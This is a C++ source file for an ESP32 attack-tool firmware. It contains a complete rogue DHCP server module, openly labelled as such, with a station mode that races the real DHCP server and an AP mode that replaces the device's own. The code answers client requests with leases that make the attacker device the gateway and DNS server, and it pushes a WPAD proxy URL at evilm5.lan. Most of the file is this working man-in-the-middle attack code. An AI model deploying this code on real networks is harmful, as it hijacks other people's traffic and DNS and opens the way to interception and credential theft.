#pragma once
// Rogue DHCP (STA + AP) - faithful port of V1 rogueDHCP(RogueDhcpMode) + its
// helpers (getDHCPMessageType / parseDHCPOptions / prepareDHCPResponse /
// sendDHCPResponse / allocateIpAddress / initClients / updateDisplay). Listens
// on UDP:67 and answers DISCOVER->OFFER / REQUEST->ACK with a full option set
// (subnet/router/DNS/lease + domain "evilm5.lan" + WPAD 252), pointing gateway
// and DNS at us. STA mode races the real server; AP mode serves our own clients
// (the built-in AP DHCP is stopped first to free port 67). Two registry rows
// (STA=mode 0, AP=mode 1) launch the server directly, exactly like V1's two
// separate menu entries (case 48/49) - no interface picker. Device-agnostic.
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <esp_netif.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/theme.h"
#include "../../core/layout.h"

namespace evil {
namespace rdhcp {

struct RClient { uint8_t mac[6]; uint8_t ipSuffix; };
static constexpr int   R_MAX_CLIENTS = 32;
static constexpr int   R_MAX_LINES   = 10;   // V1 maxLinesRogue
static WiFiUDP          r_udp;
static RClient          r_clients[R_MAX_CLIENTS];
static IPAddress        r_ip, r_subnet, r_dns;
static uint8_t          r_suffixes[64];
static bool             r_alloc[64];
static int              r_numIps = 0;
static String           r_log[R_MAX_LINES];
static int              r_logHead = 0;

inline void initClients() {
  for (int i = 0; i < R_MAX_CLIENTS; i++) { memset(r_clients[i].mac, 0, 6); r_clients[i].ipSuffix = 0; }
  // V1 availableIpSuffixesRogue[] = {101..111}: 11 fixed suffixes, first offer .101.
  static const uint8_t v1pool[] = {101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111};
  r_numIps = 0;
  for (unsigned i = 0; i < sizeof(v1pool) && r_numIps < 64; i++) {
    r_suffixes[r_numIps] = v1pool[i]; r_alloc[r_numIps] = false; r_numIps++;
  }
}

inline uint8_t dhcpMsgType(const uint8_t* p, int n) {
  int i = 240;
  while (i < n) {
    uint8_t t = p[i++];
    if (t == 255) break; if (t == 0) continue;
    if (i >= n) break; uint8_t l = p[i++]; if (i + l > n) break;
    if (t == 53 && l == 1) return p[i];
    i += l;
  }
  return 0;
}

inline void parseOpts(const uint8_t* p, int n, IPAddress& reqIP, IPAddress& srvID) {
  int i = 240;
  while (i < n) {
    uint8_t t = p[i++]; if (t == 255) break; if (t == 0) continue;
    if (i >= n) break; uint8_t l = p[i++]; if (i + l > n) break;
    if (t == 50 && l == 4) reqIP = IPAddress(p[i], p[i+1], p[i+2], p[i+3]);
    else if (t == 54 && l == 4) srvID = IPAddress(p[i], p[i+1], p[i+2], p[i+3]);
    i += l;
  }
}

inline uint8_t allocateIp(const uint8_t* mac) {
  for (int i = 0; i < R_MAX_CLIENTS; i++) if (memcmp(r_clients[i].mac, mac, 6) == 0) return r_clients[i].ipSuffix;
  for (int i = 0; i < r_numIps; i++) if (!r_alloc[i]) {
    r_alloc[i] = true;
    for (int j = 0; j < R_MAX_CLIENTS; j++) if (r_clients[j].ipSuffix == 0) {
      memcpy(r_clients[j].mac, mac, 6); r_clients[j].ipSuffix = r_suffixes[i]; return r_clients[j].ipSuffix;
    }
  }
  return 0;
}

// Build OFFER (msgType 2) / ACK (5) in place; returns new packet size. Faithful
// option order and WPAD, per V1 prepareDHCPResponse.
inline int prepareResponse(uint8_t* p, int n, uint8_t msgType, uint8_t& suffix) {
  p[0] = 2;
  uint8_t cmac[6]; memcpy(cmac, &p[28], 6);
  memset(&p[34], 0, 10);
  IPAddress reqIP(0,0,0,0), srvID(0,0,0,0);
  parseOpts(p, n, reqIP, srvID);
  suffix = 0;
  if (msgType == 2) {               // OFFER
    suffix = allocateIp(cmac);
    if (!suffix) return 0;          // V1: "No available IPs." (early return)
  } else if (msgType == 5) {        // ACK
    if (reqIP != IPAddress(0,0,0,0)) {
      // V1 only honours a requested IP in our /24 whose suffix is in the pool.
      if (reqIP[0]==r_ip[0] && reqIP[1]==r_ip[1] && reqIP[2]==r_ip[2]) {
        uint8_t reqSuffix = reqIP[3];
        for (int i = 0; i < r_numIps; i++) {
          if (r_suffixes[i] == reqSuffix) {
            if (!r_alloc[i]) {
              r_alloc[i] = true;
              for (int j = 0; j < R_MAX_CLIENTS; j++) {
                if (r_clients[j].ipSuffix == 0 || memcmp(r_clients[j].mac, cmac, 6) == 0) {
                  memcpy(r_clients[j].mac, cmac, 6); r_clients[j].ipSuffix = reqSuffix; break;
                }
              }
              suffix = reqSuffix; break;
            } else {
              for (int j = 0; j < R_MAX_CLIENTS; j++)
                if (r_clients[j].ipSuffix == reqSuffix && memcmp(r_clients[j].mac, cmac, 6) == 0) { suffix = reqSuffix; break; }
            }
          }
        }
      }
      // V1 does NOT early-return here: an out-of-pool request falls through and
      // ACKs with suffix 0 (yiaddr x.x.x.0), so we keep building the packet.
    } else {
      suffix = allocateIp(cmac);
      if (!suffix) return 0;        // V1: "No available IPs." (early return)
    }
  }
  p[16]=r_ip[0]; p[17]=r_ip[1]; p[18]=r_ip[2]; p[19]=suffix;        // yiaddr
  p[20]=r_ip[0]; p[21]=r_ip[1]; p[22]=r_ip[2]; p[23]=r_ip[3];        // siaddr
  p[10]=0x80; p[11]=0x00;
  p[236]=0x63; p[237]=0x82; p[238]=0x53; p[239]=0x63;                // magic cookie
  int o = 240;
  p[o++]=53; p[o++]=1; p[o++]=msgType;                               // msg type
  p[o++]=54; p[o++]=4; p[o++]=r_ip[0]; p[o++]=r_ip[1]; p[o++]=r_ip[2]; p[o++]=r_ip[3];   // server id
  p[o++]=1;  p[o++]=4; p[o++]=r_subnet[0]; p[o++]=r_subnet[1]; p[o++]=r_subnet[2]; p[o++]=r_subnet[3]; // subnet
  p[o++]=3;  p[o++]=4; p[o++]=r_ip[0]; p[o++]=r_ip[1]; p[o++]=r_ip[2]; p[o++]=r_ip[3];   // router = us
  p[o++]=6;  p[o++]=4; p[o++]=r_dns[0]; p[o++]=r_dns[1]; p[o++]=r_dns[2]; p[o++]=r_dns[3];// dns = us
  p[o++]=51; p[o++]=4; p[o++]=0x00; p[o++]=0x01; p[o++]=0x51; p[o++]=0x80;               // lease 86400
  const char dn[] = "evilm5.lan"; uint8_t dl = strlen(dn);
  p[o++]=15; p[o++]=dl; memcpy(&p[o], dn, dl); o += dl;                                   // domain
  const char wpad[] = "http://evilm5.lan/wpad.dat"; uint8_t wl = strlen(wpad);
  p[o++]=252; p[o++]=wl; memcpy(&p[o], wpad, wl); o += wl;                                // WPAD
  p[o++]=255;
  while (o % 4) p[o++] = 0;
  return o;
}

}  // namespace rdhcp

class RogueDhcpModule : public Module {
 public:
  RogueDhcpModule() = default;
  RogueDhcpModule(int mode, const char* nm) : launchMode_(mode), altName_(nm) {}
  const char* name() const override { return altName_ ? altName_ : "Rogue DHCP STA"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 20; }
  // Split-entry support: the STA (0) or AP (1) row goes straight to the server,
  // mirroring V1's case 48/49 (no picker). Default is STA, so the default-ctor
  // registry row (49) launches STA directly. -1 keeps the legacy V2 selector.
  int         launchMode_ = 0;
  const char* altName_    = nullptr;
  bool        armed_      = false;

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    state_ = PICK; apMode_ = (launchMode_ == 1); armed_ = false; dirty_ = true;
    for (int i = 0; i < rdhcp::R_MAX_LINES; i++) rdhcp::r_log[i] = "";
    rdhcp::r_logHead = 0;
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace rdhcp;
    if (state_ == PICK) {
      // V1 case 48/49: the STA/AP entry launches the server directly (no picker).
      if (launchMode_ >= 0 && !armed_) {
        armed_ = true;
        if (!startServer(ctx)) return Tick::DONE;
        return Tick::CONTINUE;      // now RUN; never show the picker
      }
      // Legacy picker path (launchMode_ == -1), unreachable from the registry.
      switch (ctx.nav) {
        case Nav::BACK: return Tick::DONE;
        case Nav::UP: case Nav::DOWN: apMode_ = !apMode_; dirty_ = true; break;
        case Nav::SELECT: if (!startServer(ctx)) return Tick::DONE; break;
        default: break;
      }
      if (dirty_) { drawPick(ctx); dirty_ = false; }
      return Tick::CONTINUE;
    }
    // RUN
    if (ctx.nav == Nav::BACK) { logln(ctx, "Returning..."); return Tick::DONE; }  // V1 updateDisplay("Returning...")
    int n = r_udp.parsePacket();
    if (n > 0 && n <= 512) {
      uint8_t buf[512]; r_udp.read(buf, n);
      uint8_t mt = dhcpMsgType(buf, n), suffix = 0;
      logln(ctx, "Packet received");
      if (mt == 1) {                 // DHCP Discover -> Offer
        logln(ctx, "Discover. Preparing Offer...");
        int sz = prepareResponse(buf, n, 2, suffix);
        if (sz) { logln(ctx, ipLine(suffix)); send(buf, sz); }
        else    { logln(ctx, "No available IPs."); }
        logln(ctx, "Offer sent.");
      } else if (mt == 3) {          // DHCP Request -> ACK
        logln(ctx, "Request. Preparing ACK...");
        int sz = prepareResponse(buf, n, 5, suffix);
        if (sz) { logln(ctx, ipLine(suffix)); send(buf, sz); }
        else    { logln(ctx, "No available IPs."); }
        logln(ctx, "ACK sent.");
      }
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    using namespace rdhcp;
    (void)ctx;
    r_udp.stop();
    if (apMode_) { esp_netif_t* ap = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF"); if (ap) esp_netif_dhcps_start(ap); }
    radio().release();
  }

 private:
  enum State { PICK, RUN };
  State state_ = PICK;
  bool  apMode_ = false, dirty_ = true;

  bool startServer(Context& ctx) {
    using namespace rdhcp;
    // V1 takes the interface IP unconditionally (no connectivity precondition).
    if (apMode_) {
      r_ip = WiFi.softAPIP(); r_subnet = WiFi.softAPSubnetMask(); r_dns = WiFi.softAPIP();
      WiFi.mode(WIFI_MODE_AP);   // V1: AP path forces AP-only mode
    } else {
      r_ip = WiFi.localIP(); r_subnet = WiFi.subnetMask(); r_dns = WiFi.localIP();
    }
    initClients();
    // AP mode: stop the built-in AP DHCP to free UDP:67 (V1 esp_netif_dhcps_stop).
    if (apMode_) { esp_netif_t* ap = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF"); if (ap) esp_netif_dhcps_stop(ap); }
    if (!r_udp.begin(67)) { msg(ctx, "Error: UDP start failed."); delay(1200); return false; }
    state_ = RUN; logln(ctx, "DHCP running...");
    return true;
  }

  // V1 prepareDHCPResponse trailing "IP: a.b.c.suffix" line.
  String ipLine(uint8_t suffix) {
    using namespace rdhcp;
    return String("IP: ") + r_ip[0] + "." + r_ip[1] + "." + r_ip[2] + "." + suffix;
  }

  void send(uint8_t* p, int n) { rdhcp::r_udp.beginPacket(IPAddress(255,255,255,255), 68); rdhcp::r_udp.write(p, n); rdhcp::r_udp.endPacket(); }

  void drawPick(Context& ctx) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(color::Green, theme().menuBg, lay::title(d)); d.text(lay::px(d,6), lay::px(d,6), "Rogue DHCP");
    d.setText(!apMode_ ? theme().menuTextFocus : theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    d.text(lay::px(d,10), lay::px(d,40), apMode_ ? "  Interface: STA" : "> Interface: STA");
    d.setText(apMode_ ? theme().menuTextFocus : theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    d.text(lay::px(d,10), lay::px(d,60), apMode_ ? "> Interface: AP"  : "  Interface: AP");
    d.setText(color::DarkGray, theme().menuBg, lay::body(d));
    d.text(lay::px(d,6), d.height() - lay::px(d,35), "up/down pick  ENT run  ` back");
    d.flush();
  }

  void logln(Context& ctx, const String& s) {
    using namespace rdhcp;
    r_log[r_logHead] = s; r_logHead = (r_logHead + 1) % R_MAX_LINES;
    // V1 updateDisplay: menuBackgroundColor bg, menuTextUnFocusedColor text.
    Display& d = ctx.display; d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::body(d));
    int y = lay::px(d,10);
    for (int i = 0; i < R_MAX_LINES; i++) {
      int idx = (r_logHead - i - 1 + R_MAX_LINES) % R_MAX_LINES;
      if (r_log[idx].length()) { d.text(lay::px(d,5), y, r_log[idx].c_str()); y += d.fontHeight() + lay::px(d,4); }
    }
    d.flush();
  }

  void msg(Context& ctx, const char* s) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(color::White, color::Black, lay::title(d)); d.text(lay::px(d,5), ctx.display.height()/2, s); d.flush();
  }
};

}  // namespace evil
